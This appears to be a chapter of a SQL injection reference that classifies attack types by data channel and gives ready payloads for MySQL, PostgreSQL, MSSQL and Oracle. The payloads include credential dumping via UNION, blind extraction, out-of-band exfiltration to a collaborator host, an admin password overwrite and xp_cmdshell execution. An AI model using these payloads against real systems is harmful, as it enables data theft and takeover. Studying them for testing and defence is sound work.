# Types & Variants

SQLi is classified by **how the answer gets back to you** (the channel), not by the
payload. The same injection point often supports several channels; pick the fastest one
that works. Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## The two axes

1. **Channel** — where the extracted data (or the confirmation) comes back:
   *in-band* (same response), *inferential/blind* (inferred from behaviour), or
   *out-of-band* (a separate connection the DB makes).
2. **Timing of the sink** — *first-order* (your request is the vulnerable query) vs
   *second-order* (your input is stored, then used unsafely by a later query).

---

## 1. In-band SQLi (data returns in the HTTP response)

The fastest class: the DB result or error is rendered back to you.

### 1a. Error-based
The app leaks DBMS error text; you coerce the *data you want into the error message*.
Works even when query results are never displayed, as long as errors are.
```sql
-- MySQL (XPath error carries the data)
' AND extractvalue(1,concat(0x7e,(SELECT @@version)))-- -
-- PostgreSQL (cast error carries the data)
' AND 1=CAST((SELECT current_user) AS int)-- -
-- MSSQL (conversion error carries the data)
' AND 1=CONVERT(int,(SELECT @@version))-- -
```
⚑ Detect: a single `'` returns a 500/stack-trace that a valid value doesn't. If errors
are suppressed but a generic "error page" differs from "ok", you still have a **boolean**
oracle (below).

### 1b. UNION-based ★
Append a `UNION SELECT` to pull arbitrary columns into the result set. Requires: the
query returns rows to the page, you know the **column count**, and at least one column is
a **compatible type** (usually string) for your data.
```sql
' UNION SELECT NULL,username,password FROM users-- -
```
See `03` §B and `02` for column-count discovery (`ORDER BY n` / `NULL` padding) and
type-matching. Highest-bandwidth extraction when available.

---

## 2. Inferential / blind SQLi (no data in the response — you infer it)

The page never shows query results *or* errors, but its behaviour changes with a
true/false condition. You extract data one bit/char at a time.

### 2a. Boolean-based blind ★
A condition changes the response (content length, a word, a status) between TRUE and
FALSE. Extract with comparisons + binary search.
```sql
' AND (SELECT SUBSTRING(username,1,1) FROM users LIMIT 1)='a'-- -
' AND ASCII(SUBSTRING((SELECT ‹col› FROM ‹tbl› LIMIT 1),‹n›,1))>77-- -
```

### 2b. Time-based blind ★
No visible differential at all — make the DB *sleep* when a condition is true and measure
response time. The universal fallback; works when nothing reflects and no error leaks.
```sql
-- MySQL           ' AND IF(1=1,SLEEP(5),0)-- -
-- PostgreSQL      '; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END-- -
-- MSSQL           '; IF(1=1) WAITFOR DELAY '0:0:5'-- -
-- Oracle          ' AND 1=(CASE WHEN (1=1) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 1 END)-- -
```
⚑ Network jitter: use a long delay (5–10s), repeat, and compare against a FALSE baseline.

---

## 3. Out-of-band (OOB) SQLi

You can't see rows, errors, *or* a timing/boolean diff — but you can make the DB open a
**new network connection** (DNS or HTTP) to a host you control, and smuggle data in it.
Great for fully blind / asynchronous / firewalled-response situations.
```sql
-- MySQL (Windows, UNC path → DNS/SMB lookup to your collaborator)
' UNION SELECT LOAD_FILE(CONCAT('\\\\',(SELECT @@version),'.‹ID›.oast.site\\x'))-- -
-- MSSQL
'; EXEC master..xp_dirtree '\\‹data›.‹ID›.oast.site\x'-- -
-- Oracle (DNS)
' AND extractvalue(xmltype('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "http://'||(SELECT user FROM dual)||'.‹ID›.oast.site/">%p;]>'),'/l') IS NULL-- -
```
Full per-DBMS OOB matrix in `06-blind-and-oob.md`. Confirm with
[OOB SQLi background (Invicti)](https://www.invicti.com/learn/out-of-band-sql-injection-oob-sqli/).

---

## 4. Stacked / batched queries

Terminate the original statement with `;` and append a second, *independent* statement
(`INSERT`, `UPDATE`, `DROP`, `EXEC`, stored-proc call). Enables writes, privesc, and RCE —
not just reads.
```sql
'; UPDATE users SET password='x' WHERE username='admin'-- -
'; EXEC xp_cmdshell 'whoami'-- -
```
⚑ **Driver-dependent.** Many APIs execute one statement per call. Commonly available:
MSSQL (ADO/JDBC), PostgreSQL, SQLite (`executescript`), MySQL via some connectors
(mysqli multi-query, `.NET`), PHP PDO with emulated prepares. Classic `mysql_query()`
runs a single statement → stacking fails there (but error/UNION/blind still work).

---

## 5. Second-order SQLi

Your input is **stored safely** during request 1 (often parameterized or escaped on
insert), then **read back and concatenated** unsafely into a query during request 2
(profile view, admin report, cron job). The injection fires elsewhere/later.
```
Register username:  admin'-- -
Later, a "change password" query does:  ... WHERE username='admin'-- -' ...
```
⚑ Escaping on write ≠ safe: if the stored value is later placed into SQL without
re-parameterizing, the stored quote becomes live. Detail + hunting in `08`.

---

## 6. Routed / "double" injection

The injectable query's *result* is used to build a **second** query whose output you can
see. You inject so that the first query returns a payload that then injects the second.
Classic where a search feeds an internal lookup. Covered in `08`.

---

## Quick selector

| You can see… | Use |
|---|---|
| Query rows on the page | **UNION** (`03` §B) |
| DB error text | **Error-based** (`03` §C) |
| Only a TRUE/FALSE-shaped difference | **Boolean blind** (`03` §D, `06`) |
| Nothing — but response can hang | **Time blind** (`03` §E, `06`) |
| Nothing at all, response channel dead | **OOB** DNS/HTTP (`03` §F, `06`) |
| A write/second statement is accepted | **Stacked** (`03` §G) |
| Input is stored then reused | **Second-order** (`08`) |

> Try channels in order of bandwidth: UNION ≫ error ≫ boolean ≫ time ≫ OOB. But always
> keep time and OOB in your pocket — they work when everything else is blind.
